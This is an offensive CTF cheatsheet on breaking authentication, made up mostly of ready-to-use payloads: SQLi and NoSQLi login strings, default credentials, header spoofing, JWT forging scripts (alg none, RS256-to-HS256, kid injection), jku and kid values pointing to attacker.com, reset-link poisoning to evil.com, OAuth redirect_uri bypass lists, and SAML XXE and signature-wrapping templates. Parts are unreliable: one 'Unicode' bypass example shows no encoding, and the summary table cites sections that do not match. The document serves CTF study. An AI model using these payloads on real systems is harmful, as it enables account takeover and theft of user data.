# Authentication / JWT / OAuth — Hard CTF Web Cheatsheet

> Everything between "I am" and "I'm allowed". Login forms, MFA, JWT verifiers, OAuth flows, SAML, magic links, API keys, WebAuthn. CTF reality: hard auth = the spec is right, the impl is wrong. Focus on **state machine transitions** (Kettle's frame) — the bug is almost always between two correct steps.
> Easy CTF = `admin'-- -`. Hard CTF = `alg:none` blocked → swap RS256 to HS256 with public key as secret; or OAuth `state` reused → CSRF account-link; or `kid` parameter is SQL-injected to load a known key.

---

## 0. The CTF mental model (read this first)

Auth challenges have 5 walls. Every win lives at the seam between two of them:

1. **Identity wall** — who is the user claiming to be? (Username, email, phone, federated identity, public key, JWT subject.)
2. **Proof wall** — how do they prove it? (Password, OTP, signature, key, cookie.)
3. **State wall** — what session/token represents the authenticated state? (Cookie, JWT, OAuth access token, SAML assertion, session ID.)
4. **Authorization wall** — what does this identity *let them do*? (Role check, scope check, ownership check.)
5. **Federation wall** — when multiple identity providers / clients are involved, how is trust delegated? (OAuth/OIDC/SAML/WebAuthn.)

Hard CTF stacks 3–5. Wall 4 is covered in **graphql.md / sql-injection.md** (BOLA/IDOR/BFLA). This file = walls 1–3 + 5.

### Signals it's an auth challenge

- Login / register / OTP / 2FA / reset / "verify your email" / "click magic link" feature.
- JWT in cookies / Authorization header / response body (3 base64 segments separated by `.`).
- OAuth redirect (`/authorize?response_type=code&client_id=...&redirect_uri=...`).
- SAML POST binding (`SAMLResponse=...` base64 XML).
- WebAuthn challenge response.
- `Set-Cookie: connect.sid=...` / `JSESSIONID` / `PHPSESSID` / `_rails_session`.
- "Forgot password" / "magic link" / "verify code" emails.
- Multi-tenant SaaS with /tenant/login.
- "Login with Google / GitHub / Apple" buttons.

### Identification — first probes

1. Hit the login form with valid-looking junk — read the error. Does it say "user not found" vs "wrong password"? → username enumeration.
2. Submit no/empty password → check 200 / 401.
3. Examine all cookies + tokens after login. Decode each (JWT? signed? encrypted? structure?).
4. Trace the **OAuth full flow** by clicking "Login with Google" — note every redirect, every parameter.
5. Look for hidden auth endpoints: `/login.json`, `/api/auth/`, `/api/v1/login`, `/oauth/token`, `/saml/acs`, `/.well-known/openid-configuration`.

---

# PART A — Login / Auth bypass

---

## 1. Common login bypasses

### 1.1 SQLi in login

(See sql-injection.md §5 in full.) The classics:

```
admin' OR '1'='1'-- -
admin'-- -
admin'#
') OR ('1'='1
" OR ""="
admin' OR 1=1 LIMIT 1-- -
admin' UNION SELECT 'admin','5f4dcc3b5aa765d61d8327deb882cf99'-- -
```

### 1.2 NoSQLi (Mongo) operator injection in login

```json
{"user":"admin","password":{"$ne":null}}
{"user":"admin","password":{"$gt":""}}
{"user":"admin","password":{"$regex":"^a"}}
{"user":{"$in":["admin","root"]},"password":{"$ne":""}}
```

URL-form:

```
user[$ne]=&password[$ne]=
user=admin&password[$ne]=
```

(See sql-injection.md PART B.)

### 1.3 Response manipulation

After login, if the **client** trusts a field in the response (`{"success":false}` → 401 redirect), you can intercept and change `false→true`, `false→admin` — Burp Match-and-Replace.

Modern CTF: server-rendered responses where the *redirect URL* leaks a magic token. Tamper.

### 1.4 Default / weak credentials

Always try first:

```
admin / admin
admin / password
admin / changeme
root / root
test / test
guest / guest
user / user
demo / demo
admin / 123456
admin / admin123
administrator / administrator
admin / admin@1234
```

Plus app-specific:

```
weblogic / Oracle@123
elastic / changeme
postgres / postgres
sa / (empty)
sa / sa
oracle / oracle
joomla / joomla
```

### 1.5 Username enumeration

Differential signals:

- **Different error**: "user not found" vs "wrong password" → enum.
- **Different response time**: bcrypt only runs on real users → real users slower.
- **Different status code**: 404 vs 401.
- **Different page redirect**: `/login?err=user` vs `/login?err=pass`.
- **Forgot-password**: "we sent an email" vs "no account with that email".
- **Register flow**: "username taken" vs "username available".

### 1.6 Email enumeration via "forgot password"

```
POST /forgot-password
email=test@target.com
```

- 200 + "email sent" → exists.
- 200 + "no such email" → doesn't exist.
- Length difference between responses → enum even with generic message.

### 1.7 Login throttling bypass via X-Forwarded-For

Some apps rate-limit per IP. Set `X-Forwarded-For: <random>` per request → burst past lockout.

```
X-Forwarded-For: 9.9.9.9
X-Real-IP: 9.9.9.9
X-Originating-IP: 9.9.9.9
True-Client-IP: 9.9.9.9
CF-Connecting-IP: 9.9.9.9
```

### 1.8 Login race (single-packet)

(See race-condition.md.) Race 30 login attempts past per-account lockout counter.

### 1.9 Null-byte / Unicode normalization

```
admin\x00
admin%00
ad‍min     (zero-width joiner)
ad%E2%80%8Cmin
Admin     (case bypass in case-insensitive comparisons)
```

If app strips trailing nulls/whitespace but DB stores with them → mismatch.

### 1.10 Length truncation (MySQL)

`username` is `VARCHAR(20)`. Insert `admin                      x` (24 chars, "admin" + 19 spaces + "x"). MySQL strict mode off → silently truncates to `admin                    ` (20 chars). On read, trailing spaces ignored → `admin` matches.

Now login as `admin` with YOUR password.

### 1.11 Array vs string confusion (PHP)

```
?username[]=admin&password[]=anything
```

PHP `if($user == md5($pass))` becomes `array == md5(array) = NULL == NULL = true` in loose comparison.

### 1.12 PHP loose comparison (`==`)

Stored password is `0e123456789...` (starts with `0e`). PHP loose-compares to `0e789999...` → both treated as `0 * 10^N = 0`. Equal.

So passwords with hashes like `0e...` match any other `0e...`. Bug class: PHP magic hashes.

Magic hash collisions (`md5`):
- `240610708` → `0e462097431906509019562988736854`
- `QNKCDZO`  → `0e830400451993494058024219903391`

Use as password if app does `==` not `===`.

### 1.13 Header-based auth bypass

Look for trusted internal headers:

```
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-User: admin
X-Remote-User: admin
X-Authenticated-User: admin
X-User-Email: admin@target.com
X-Trusted-Auth: 1
X-Internal: true
X-Forwarded-Host: internal.target.com
X-Real-IP: 127.0.0.1
```

Internal admin endpoints sometimes trust these from "the load balancer".

### 1.14 Path traversal in login redirect

```
GET /login?redirect=/admin
GET /login?redirect=//attacker.com/
GET /login?redirect=https://evil.com
GET /login?next=/api/internal
```

After successful login, server redirects → if validation poor, you redirect to attacker site (open redirect → CSRF/phishing).

### 1.15 OPTIONS / TRACE / verb tampering

Some apps only protect GET/POST. Try:

```
OPTIONS /admin
TRACE /admin
PUT /admin
PATCH /admin
HEAD /admin
GET /admin (with X-HTTP-Method-Override: PUT)
```

### 1.16 Capitalization in HTTP methods

```
get /admin
Get /admin
GeT /admin
```

Some frameworks (older) are case-sensitive on method while spec is not.

### 1.17 Cookies trusted at admin path

App sets cookie like `role=user`. Tamper to `role=admin`. (Almost never works in modern, but try.)

### 1.18 Cookie tossing (cross-subdomain)

If your subdomain can set cookies on the parent domain (`Domain=.target.com`), you can write `session=<attacker_session>` for `target.com` → session fixation.

(See csrf.md §2.5 for full chain.)

---

## 2. Password reset bugs

### 2.1 Password reset poisoning (Host header)

```
POST /forgot-password
Host: evil.com               ← attacker controls this
X-Forwarded-Host: evil.com

email=victim@target.com
```

If server builds the reset link from `Host:`, victim gets:

```
https://evil.com/reset?token=<TOKEN>
```

Victim clicks → token leaks to attacker.

### 2.2 Reset token in URL leaks via Referer

Reset URL: `https://target.com/reset?token=XYZ`. If reset page loads third-party scripts (Google Analytics, Hotjar), they see Referer = full URL with token.

### 2.3 Reset token predictability

- Sequential token (`token=1234`, `token=1235`).
- Timestamp-based (`token=1729453821`).
- Short / low-entropy.
- Predictable random — Math.random(), or seeded PRNG with leaked seed.

### 2.4 Reset endpoint accepts both email + token

```
POST /reset
email=victim@target.com
token=XYZ
password=newpw
```

If server only checks token validity, not whose email it was issued for → use ANY valid token for ANY email.

Similarly: if request body has `email` and `token` but only validates `token`, change email to victim's.

### 2.5 Token reuse (no one-time check)

After successful reset, token should be deleted. If it isn't → reuse to take over multiple times.

### 2.6 Race: token used twice

(See race-condition.md.) Race 30 reset-with-token requests on same token → if not atomic, reset multiple accounts.

### 2.7 Reset for a different user (IDOR)

```
POST /reset
userId=1                     ← change to victim
password=newpw
```

Some apps trust client-supplied userId.

### 2.8 Reset link to admin

If reset link only checks token's domain and not target user, you may set victim user's email to your own → reset → log in as admin.

### 2.9 Reset via OAuth account linking

Link your OAuth account (Google/GitHub) to admin's account via email-match → log in via OAuth as admin.

### 2.10 Password change without old password

```
POST /change-password
new_password=hackme
```

If endpoint doesn't require current password → CSRF + race for ATO.

### 2.11 Token via response

Sometimes the reset endpoint *returns* the reset token in JSON (for SPAs to use in URL). Inspect response.

---

## 3. MFA / 2FA bypass

### 3.1 Step skip

After password step, client redirected to `/mfa`. Try directly navigating to `/dashboard` — sometimes the auth check at `/dashboard` only checks password-stage cookie.

### 3.2 MFA brute via aliases/batches/single-packet race

(See graphql.md §8.2 + race-condition.md §9.2.) Race 1,000,000 6-digit OTP guesses via single-packet attack → 0–10% chance of hit in one round.

### 3.3 MFA brute via no rate limit

If endpoint has no rate limit at all → ffuf/Burp Intruder 1M codes.

### 3.4 MFA via response manipulation

`{"valid":false}` → swap to `true` in proxy. (Surprising how often this works for SPA flows where the client decides the next step.)

### 3.5 MFA bypass via remember-device cookie

```
Cookie: mfa_passed=true
Cookie: device_trusted=true
```

If these are unsigned, set them and skip MFA.

### 3.6 MFA bypass via account recovery

App allows "lost device → email recovery". If email recovery doesn't require MFA but logs you in → MFA bypass.

### 3.7 MFA setup race

If you can set up MFA *concurrent* with password reset, you may register your TOTP on victim's account before victim's session is finalized.

### 3.8 MFA backup code abuse

Backup codes often have shorter entropy. Brute them.

### 3.9 MFA via concurrent session

User logs in on device A (no MFA on remember-device), and also on device B (requires MFA). If session is shared → bypass.

### 3.10 SMS OTP intercept (SIM swap / SS7 / number-port)

Out of scope for CTF usually; relevant in real bug bounty.

---

## 4. Session management bugs

### 4.1 Session fixation

Attacker sets a known session cookie → victim logs in using it → attacker now has authenticated session.

```
1. attacker: GET /  → server gives session=ABC
2. attacker: send victim a link with ?PHPSESSID=ABC OR uses cookie-tossing on subdomain
3. victim: clicks → logs in → server marks session=ABC as authenticated
4. attacker: uses session=ABC → ATO
```

Defense: rotate session after login. Bug = no rotation.

### 4.2 Session not invalidated on logout

```
1. Login → session=ABC
2. Logout → "logged out" but session=ABC still works
3. Use it later → still authenticated
```

### 4.3 Session not invalidated on password change

Useful when victim changes password (suspecting compromise). If old session still valid, attacker keeps access.

### 4.4 Predictable session IDs

Sequential, timestamp-based, low-entropy → brute / predict.

```
session = base64("user1:1729453821")
```

Decode + alter.

### 4.5 Session in URL

`https://target.com/dashboard?session=XYZ` → leaks via Referer / browser history.

### 4.6 Cross-subdomain session leak

`Set-Cookie: session=...; Domain=.target.com` shared across all subdomains → XSS on `dev.target.com` reads `prod.target.com`'s cookie.

### 4.7 SameSite none / Lax

`Set-Cookie: session=...; SameSite=None; Secure` → cross-site CSRF works. (See csrf.md.)

### 4.8 Cookie flag absence

- No `HttpOnly` → XSS reads it.
- No `Secure` → MITM on HTTP route.
- No `__Host-` / `__Secure-` prefix → cookie may be from subdomain.

### 4.9 Persistent "remember me" tokens

```
Cookie: remember_token=BASE64(user_id:hash)
```

- Token bound to user but not bound to session — old token works after password change.
- Sequence prediction.
- Token in DB but not invalidated on logout.
- Stolen token usable indefinitely.

### 4.10 Session in JWT

JWT used as session. All JWT attacks apply (§ PART B).

---

## 5. Account takeover (ATO) primitives — quick reference

| Primitive                                       | Result                          |
|-------------------------------------------------|---------------------------------|
| Email change without re-auth                    | Change victim email → reset pw  |
| Password change without old password            | Direct ATO                      |
| Email change via IDOR                            | Same                            |
| Email change pending — second-account hijack     | Race / replay                   |
| Reset token leak via host header                 | §2.1                            |
| Reset token via Referer                          | §2.2                            |
| Reset via IDOR                                   | §2.7                            |
| OAuth account-link without verifying email       | §17                             |
| OAuth code reuse                                  | §15                             |
| SAML XSW / signature stripping                   | §28                             |
| WebAuthn cross-origin / replay                   | §29                             |
| JWT none/HS256-RS256 confusion                   | § PART B                        |
| MFA bypass via response manipulation             | §3.4                            |
| Session fixation                                  | §4.1                            |

---

# PART B — JWT

---

## 6. JWT structure (refresher)

```
header.payload.signature
```

All three base64url-encoded (no padding). Decode separately.

**Header:**
```json
{"alg":"HS256","typ":"JWT","kid":"key-id"}
```

**Payload:**
```json
{"sub":"alice","exp":1729453821,"iat":1729453000,"iss":"target.com","role":"user"}
```

**Signature:** depends on `alg`:
- `HS256/384/512` — HMAC with shared secret.
- `RS256/384/512` — RSA-PKCS1.
- `ES256/384/512` — ECDSA.
- `PS256/384/512` — RSA-PSS.
- `EdDSA` — Ed25519.
- `none` — no signature.

### 6.1 Always decode

```
echo -n '<jwt>' | cut -d. -f1 | base64 -d 2>/dev/null
echo -n '<jwt>' | cut -d. -f2 | base64 -d 2>/dev/null
echo -n '<jwt>' | cut -d. -f3 | base64 -d 2>/dev/null | xxd
```

Or use **jwt.io** (paste; never paste anything real-sensitive online — they cache).

Or **jwt_tool**:
```
jwt_tool <jwt> -V                       # info
jwt_tool <jwt> -T                       # tamper
jwt_tool <jwt> -X i                     # invalid sig attacks
jwt_tool <jwt> -C -d wordlist.txt       # crack HS secret
```

---

## 7. JWT algorithm attacks ⭐⭐⭐

### 7.1 `alg: none`

```json
{"alg":"none","typ":"JWT"}
```

Tamper to none, drop the signature segment:

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

Note the trailing dot — empty signature segment.

Variants when filter blocks `none`:

```
None
NONE
nONE
nOnE
nul          (rare custom impl)
""            (empty alg field)
```

### 7.2 `alg: none` filter bypass — Unicode case

```json
{"alg":"none","typ":"JWT"}
```

Encoded `n` → JSON decodes to `none`, regex filter misses.

### 7.3 RS256 → HS256 confusion ⭐⭐⭐

Server has RSA public key for RS256 verify. Attacker:

1. Get RSA public key (`/jwks.json`, `/.well-known/jwks.json`, or extract from another JWT response, or guess `/public.pem`).
2. Forge JWT with `"alg":"HS256"`.
3. **Sign with HMAC-SHA256 using the public key bytes as the HMAC secret.**
4. Server reads `alg=HS256`, fetches "the public key" (same one), uses it as HMAC secret → verify succeeds.

```python
import jwt
with open('public.pem') as f: pub = f.read()
forged = jwt.encode({"sub":"admin","role":"admin"}, pub, algorithm="HS256")
print(forged)
```

Critical: the public key must be passed **as-is** (with newlines, headers). Try both with and without trailing newline.

### 7.4 RS256 → HS256 — public key from cert

If app uses x.509 certs:

```
openssl x509 -in cert.pem -pubkey -noout > pub.pem
```

### 7.5 ES256 → HS256

Same trick — ECDSA public key as HMAC secret. Works if app has loose `alg`-to-key mapping.

### 7.6 Algorithm-confusion via `jwk` injection ⭐⭐

```json
{
  "alg":"RS256",
  "typ":"JWT",
  "jwk":{
    "kty":"RSA",
    "n":"<attacker's public modulus>",
    "e":"AQAB"
  }
}
```

If the server uses the `jwk` from the header to verify → forge anything signed by your private key.

### 7.7 `jku` / `x5u` injection ⭐⭐

```json
{
  "alg":"RS256",
  "typ":"JWT",
  "jku":"https://attacker.com/jwks.json"
}
```

Server fetches your hosted JWKS → uses your public key to verify → forged.

Defenses include allowlist. Bypass via:

```
jku: https://target.com.attacker.com/jwks.json
jku: https://target.com@attacker.com/jwks.json
jku: https://target.com#@attacker.com/jwks.json
jku: https://attacker.com/?target.com
jku: https://attacker.com/?#target.com
jku: https://target.com/redirect?url=https://attacker.com/jwks.json    (open redirect chain)
```

(See ssrf.md §3 parser-confusion table.)

### 7.8 `x5c` injection

```json
{"alg":"RS256","x5c":["<attacker cert base64>"]}
```

Embed an attacker-controlled cert. Server uses the cert's pubkey to verify. Less common to be honoured but try.

### 7.9 `kid` parameter abuse ⭐⭐⭐

`kid` (Key ID) tells the server which key to use. Often used as a DB/file lookup → injection.

#### kid path traversal:

```json
{"alg":"HS256","kid":"../../../dev/null"}
```

Server reads `/dev/null` as the HMAC secret (empty string). Sign with empty string:

```python
import jwt
forged = jwt.encode({"sub":"admin"}, "", algorithm="HS256")
```

#### kid path traversal to known file:

```json
{"alg":"HS256","kid":"../../../proc/self/cmdline"}
```

Sign with whatever the cmdline content is (often predictable: `node server.js`).

#### kid SQLi:

```json
{"alg":"HS256","kid":"x' UNION SELECT 'attackersecret'-- -"}
```

If server: `SELECT secret FROM keys WHERE kid='<user>'`, SQLi returns your chosen secret → forge.

#### kid command injection:

```json
{"alg":"HS256","kid":"x; id #"}
```

If server: `exec(`openssl read-key "${kid}"`)` → RCE.

#### kid → SSRF:

```json
{"alg":"HS256","kid":"http://attacker.com/secret"}
```

Server fetches attacker URL as key → forge.

### 7.10 Header parameter injection

Add custom header values that the server may parse:

```json
{
  "alg":"HS256",
  "typ":"JWT",
  "cty":"text/xml",                  // try parsing as XML?
  "crit":["b64"],                    // crit field abuse — older libs choke
  "b64":false                        // disable signature
}
```

### 7.11 Empty / null signature

When server doesn't enforce non-empty signature even with alg!=none:

```
<header>.<payload>.
```

Some libs accept empty for any algorithm. Try.

### 7.12 Algorithm confusion via JOSE library quirks

`jose` libraries (Python/Java/Node) have historically had bugs:
- RS256 verify using HMAC primitive accidentally.
- Allow `alg` mismatch between header and key.

### 7.13 The famous CVEs

- **CVE-2015-9235** (`node-jsonwebtoken`) — `alg:none` accepted.
- **CVE-2018-1000531** (`auth0/java-jwt`) — algorithm confusion.
- **CVE-2022-21449** (Java `ECDSA`) — null signature accepted.
- **CVE-2024-21319** (.NET `Microsoft.IdentityModel`) — signature bypass.

---

## 8. JWT key cracking (HS256/384/512)

Server uses a shared secret. If weak / dictionary-able → crack.

```bash
hashcat -m 16500 jwt.txt rockyou.txt
john --format=HMAC-SHA256 jwt.txt --wordlist=rockyou.txt
jwt_tool <jwt> -C -d wordlist.txt
```

Common weak secrets:
```
secret
secretkey
mysecret
JWT_SECRET
your-256-bit-secret
my-super-secret-key
test
changeme
password
admin
keyboard cat (Express default)
```

If cracked → forge any JWT with that secret.

### 8.1 Weak secret oracle

Sometimes the secret appears in:
- `/source-map.js`, exposed `.env`, `.git/`.
- `Dockerfile` / docker-compose.
- Travis/GitHub Actions secrets leaked in build logs.
- Heap dump / memory dump.
- Error messages mentioning "JWT_SECRET undefined".

---

## 9. JWT claim abuse

### 9.1 Role / scope tamper

```json
{"sub":"alice","role":"user"}      →    {"sub":"alice","role":"admin"}
{"sub":"alice","scope":"read"}     →    {"sub":"alice","scope":"read write delete"}
{"sub":"alice","is_admin":false}   →    {"sub":"alice","is_admin":true}
{"sub":"alice","permissions":[]}   →    {"sub":"alice","permissions":["*"]}
```

(After successfully bypassing signature via §7.)

### 9.2 Sub / username swap

```json
{"sub":"alice"}    →    {"sub":"admin"}
{"email":"a@x"}    →    {"email":"admin@x"}
{"uid":1234}       →    {"uid":1}
```

Try integer IDs `1`, `2`, `0`, `-1` for special accounts.

### 9.3 Audience / issuer confusion

```json
{"aud":"target.com"}   →    {"aud":"other.com"}
{"iss":"target.com"}   →    {"iss":"attacker.com"}
```

Sometimes audience confusion lets you replay a token from one service to another (cross-service token reuse).

### 9.4 `exp` removal / extension

If verifier doesn't enforce `exp`, remove it. Or set:

```json
{"exp":9999999999}
```

Some libraries treat absent `exp` as "no expiration".

### 9.5 `nbf` (not before) tricks

```json
{"nbf":0}
{"nbf":-1}        // some libs ignore negative
```

### 9.6 Nested claims

```json
{"user":{"id":1,"role":"user"}}    →    {"user":{"id":1,"role":"admin"}}
```

### 9.7 Type juggling

```json
{"admin":"true"}     vs    {"admin":true}
{"id":"1"}           vs    {"id":1}
```

Some apps compare `claim === true` strictly; others `==`. Send the variant that loosely matches.

### 9.8 Array claim juggling

```json
{"role":["user","admin"]}
{"role":"admin"}
{"role":{"admin":true}}
```

---

## 10. JWT in transport — replay / leak

### 10.1 JWT in URL

Logging, Referer, browser history → leak. Use it (replay).

### 10.2 JWT in localStorage

XSS reads it. Standard.

### 10.3 JWT issued before logout / role change

JWT is stateless — server cannot revoke. If app changes role from admin → user, **old JWT still says admin** until `exp`.

### 10.4 JWT alg downgrade in JOSE chain

Encrypted JWE wrapping a JWS. Modify outer alg if inner verification doesn't bind.

---

# PART C — OAuth 2.0 / OIDC

---

## 11. OAuth refresher (1-minute)

### 11.1 Authorization Code flow (the common one)

```
1. User → Client: clicks "Login with Google".
2. Client → Browser: redirect to https://google.com/oauth/authorize?
       response_type=code&client_id=...&redirect_uri=https://client.com/cb&state=...&scope=email
3. User authenticates at Google.
4. Google → Browser: redirect to https://client.com/cb?code=ABC&state=...
5. Browser → Client: GET /cb?code=ABC&state=...
6. Client → Google (server-to-server): POST /oauth/token  code=ABC&redirect_uri=...&client_id=...&client_secret=...
7. Google → Client: {access_token, refresh_token, id_token}
8. Client → Browser: Set-Cookie session=<id_token-derived>
```

### 11.2 PKCE (mobile / SPA)

Replace client secret with `code_challenge` (PKCE):

```
code_verifier (random) → sha256 → code_challenge → sent at step 2
At step 6, send code_verifier; server hashes, compares to code_challenge.
```

### 11.3 Implicit flow (deprecated)

Token returned directly in URL fragment — `?#access_token=...`. Don't use; if app does, it's a vulnerability surface.

### 11.4 Client Credentials

Server-to-server, no user. Bug surface: leaked client_secret.

### 11.5 Device Code (TV-style)

Polling. Bug: device_code phishing.

### 11.6 Refresh token

Long-lived; trade for new access tokens. Leak = persistent ATO.

---

## 12. OAuth `redirect_uri` bypass ⭐⭐⭐

The juiciest OAuth bug class. Server allowlists registered redirect URIs; bypass landing the auth code at attacker URL.

### 12.1 Allowlist bypasses (parser confusion)

(Mirror of ssrf.md §3 — same parser-confusion table.)

```
http://target.com.attacker.com/cb
http://target.com@attacker.com/cb
http://attacker.com#@target.com/cb
http://attacker.com?target.com/cb
http://attacker.com/target.com/cb
http://attacker.com\@target.com/cb
http://target.com:80@attacker.com/cb
http://target.com:80.attacker.com/cb
http://target.com/.attacker.com/cb
http://target.com/cb/..//../@attacker.com
http://target.com/cb/../attacker.com
http://target.com#/@attacker.com
http://target.com%2eattacker.com
http://target.com%252eattacker.com
```

### 12.2 Wildcard / suffix bypass

If allowlist is `*.target.com`:

```
http://attacker.target.com (if attacker controls a subdomain)
http://target.com.attacker.com
```

### 12.3 Path-based bypass

If allowlist is `https://target.com/cb`:

```
https://target.com/cb/../attacker
https://target.com/cb#fragment-attacker
https://target.com/cb?p=https://attacker.com
https://target.com/cb/?next=https://attacker.com   (open redirect chain)
```

### 12.4 Open-redirect chain

`https://target.com/redirect?url=https://attacker.com` is allowlisted. Use it as `redirect_uri`. Google redirects to it → it open-redirects → code lands at attacker.

### 12.5 Localhost vs 127.0.0.1

Some allowlists trust `localhost`. Squat `localhost.attacker.com` (DNS) → bypass.

### 12.6 IP-vs-hostname

If allowlist is `https://app.com` but server resolves IP → connect attacker IP.

### 12.7 Code injection via `redirect_uri`

Some apps echo `redirect_uri` into HTML → XSS / open redirect.

```
?redirect_uri=javascript:alert(1)
?redirect_uri=data:text/html,<script>alert(1)</script>
?redirect_uri=//attacker.com/
```

### 12.8 The dropped-trailing-slash trick

Registered: `https://app.com/cb` (no slash). Sent: `https://app.com/cb/` (with slash). Some servers normalize differently → bypass.

---

## 13. OAuth `state` parameter abuse (CSRF)

### 13.1 Missing state

If `state` isn't required, login CSRF:

```
1. Attacker initiates OAuth flow → gets code.
2. Attacker tricks victim into following https://target.com/cb?code=<attacker_code>.
3. Victim's session is now linked to attacker's Google account.
```

Victim browses logged in as attacker → uploads sensitive data → attacker reads.

### 13.2 Static / predictable state

Same as missing — bypass via prediction.

### 13.3 State not validated server-side

Returned but never checked.

### 13.4 State binding to wrong session

State stored per-cookie but bound to user, not to flow → cross-flow confusion.

### 13.5 Login CSRF chain → account hijack

Most paid bug: CSRF the OAuth account-link → victim's account now linkable from attacker's Google → ATO.

---

## 14. OAuth account linking ATO ⭐⭐⭐

### 14.1 Email match without verification

Victim has `victim@target.com`. Attacker creates Google account with `victim@target.com` (Google didn't verify ownership — possible with Workspace or Google Voice). Click "Login with Google" → server links by email → ATO.

### 14.2 Cross-IdP confusion

Victim has `victim@gmail.com` account on target. Attacker has GitHub account with email `victim@gmail.com` (GitHub doesn't verify). "Login with GitHub" → links to victim by email → ATO.

Defense: require email verification at link time + bind to IdP-specific subject. Bypass: missing verification.

### 14.3 Unlink-relink race

Victim has Google linked. Attacker (via CSRF) unlinks, then links attacker's Google. Now attacker's Google = victim's account.

### 14.4 Link without authentication

Endpoint `POST /link-google` doesn't require re-auth → CSRF.

### 14.5 IdP-issued tokens reused across clients

If target's OAuth client trusts any access_token signed by the IdP (without checking `aud`/`azp`), an attacker-controlled OAuth client (registered to same IdP) gets a token that target accepts.

---

## 15. OAuth code reuse / leak

### 15.1 Code reuse

Per spec, codes are one-time. If server doesn't enforce → reuse.

### 15.2 Code leak via Referer

```
GET /cb?code=ABC HTTP/1.1
Referer: ...
```

Page loads third-party scripts → Referer header (with `code`) leaks. (HTTPS-to-HTTPS only by default; HTTPS-to-HTTP strips.)

### 15.3 Code in browser history / logs

`/cb?code=ABC` in URL → browser stores it.

### 15.4 Code-vs-state binding

Race: redeem code while attacker has different state → confusion.

### 15.5 Code redemption race

Race 30 token-exchange requests with same code (race-condition.md).

---

## 16. OIDC specific

### 16.1 `id_token` algorithm bypass

`id_token` is a JWT — all JWT attacks apply.

### 16.2 `nonce` not enforced

`nonce` is OIDC's per-flow CSRF defense. If not checked, replay id_tokens.

### 16.3 `response_mode` form_post bypass

`response_mode=form_post` sends data via auto-submitting form. If page renders before POST, attacker can read.

### 16.4 Userinfo endpoint trust

`/userinfo` returns claims. If target uses `/userinfo` data unauthenticated → IdP-side spoof.

### 16.5 Discovery document poisoning

`/.well-known/openid-configuration` if user-controlled → poison endpoints.

---

## 17. PKCE bypass

### 17.1 PKCE downgrade

PKCE is opt-in. If server accepts a request without `code_challenge`, the protection is gone.

### 17.2 PKCE plain method

`code_challenge_method=plain` means challenge = verifier. No hashing. Useful for older client confusion.

### 17.3 PKCE not bound to client

If PKCE pair from one flow can validate another → confusion.

---

## 18. Misc OAuth/OIDC bugs

### 18.1 Token endpoint accepts GET

```
GET /oauth/token?grant_type=authorization_code&code=ABC...
```

Leaks code in URL.

### 18.2 Authorization-server-side request forgery (AS-SSRF)

When sending JWKS-related requests, server fetches IdP's JWKS URL. If user controls `iss` and server fetches `iss + "/.well-known/jwks.json"` → SSRF.

### 18.3 `state` length / format DoS

Server stores arbitrary-length state on session → fill up memory.

### 18.4 Refresh token rotation bypass

Spec says refresh tokens should rotate. If old refresh still works after rotation → persistent access.

---

# PART D — SAML / WebAuthn / others

---

## 19. SAML ⭐⭐

SAML is XML signed by IdP. Bugs:

### 19.1 XXE in SAML (see xxe.md §11)

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response ...>
  <saml:Issuer>&xxe;</saml:Issuer>
  ...
</samlp:Response>
```

### 19.2 XSW (Signature Wrapping) ⭐⭐⭐

Move the signed Assertion to wrap an unsigned, attacker-controlled Assertion. Server validates signature over the (still-valid) original, but extracts data from the *new* one.

8 canonical XSW variants — see Hortonworks XSW paper.

```xml
<samlp:Response>
  <saml:Assertion ID="evil">
    <saml:Subject>attacker as admin</saml:Subject>
    <saml:Assertion ID="original">  <!-- signed -->
      <ds:Signature>...valid over this...</ds:Signature>
    </saml:Assertion>
  </saml:Assertion>
</samlp:Response>
```

Tools: **SAMLRaider** Burp extension.

### 19.3 Comment injection

```xml
<saml:NameID>admin<!---->@attacker.com</saml:NameID>
```

XPath returns `admin` (text before comment). Email check ignores comment. → log in as admin.

### 19.4 Signature stripping

Some libs only verify signature if present. Strip it → unsigned assertion accepted.

### 19.5 Algorithm confusion

XML signature uses `<DigestMethod>`/`<SignatureMethod>`. Downgrade SHA256→SHA1→MD5.

### 19.6 Replay (no `OneTimeUse`)

If assertion lacks OneTimeUse condition → replay.

---

## 20. WebAuthn / Passkeys ⭐

### 20.1 Cross-origin (rpid) confusion

`rpid` should match origin. If allowlist too permissive → register on attacker.target.com, log in on target.com.

### 20.2 Challenge replay

Each authentication should use a fresh server-issued challenge. Replay = bypass.

### 20.3 Counter not enforced

Authenticators include a use counter — server should enforce monotonic increase. Cloned authenticators bypass.

### 20.4 No userVerification flag

Server accepts touchID-only (no PIN/biometric) when policy requires UV.

---

## 21. Magic link bugs

### 21.1 Magic link in URL

Same as reset token — leaks via Referer.

### 21.2 Magic link reuse

Token should be one-time. If not enforced → reuse.

### 21.3 Magic link binding

Token should be bound to the email or session that requested it. If not → use a token issued for `admin@target.com` from any browser.

### 21.4 Magic link timing

Token valid for 10 minutes? Race the use.

---

## 22. API key / token bugs

### 22.1 API keys in URL

`?api_key=...` in URLs → logged / leaked.

### 22.2 API keys in JS bundle

Open browser → search bundle for `api_key`, `token`, `secret`.

### 22.3 API keys with no scope

A read-only key works for write — server forgot to enforce.

### 22.4 Key rotation race

Old key still valid for 1h after rotation.

### 22.5 Public client_id misused as auth

Some apps treat OAuth `client_id` as a secret. It's NOT — it's public.

---

# PART E — Cross-cutting

---

## 23. Recent hard-CTF auth/JWT/OAuth archetypes (2023–2026)

1. **JWT `none` bypass** with Unicode `n`.
2. **JWT RS256→HS256** with PEM from `/jwks.json`.
3. **JWT `kid` path traversal** to `/dev/null` + empty-secret signing.
4. **JWT `jku` allowlist bypass** via `https://target.com@attacker.com/`.
5. **JWT key crack** with weak default `your-256-bit-secret`.
6. **JWT `jwk` injection** — full attacker-supplied public key embedded.
7. **OAuth `redirect_uri`** via path traversal `https://target.com/cb/../attacker`.
8. **OAuth state CSRF** account hijack.
9. **OAuth email-link without verification** → ATO via attacker-created Google account.
10. **OAuth code reuse** via single-packet race.
11. **SAML XSW** — Burp SAMLRaider.
12. **SAML XXE** to read `/flag`.
13. **SAML comment injection** in NameID.
14. **Password reset host header poisoning**.
15. **Password reset token reuse via race**.
16. **MFA bypass via response manipulation**.
17. **MFA OTP brute via single-packet attack**.
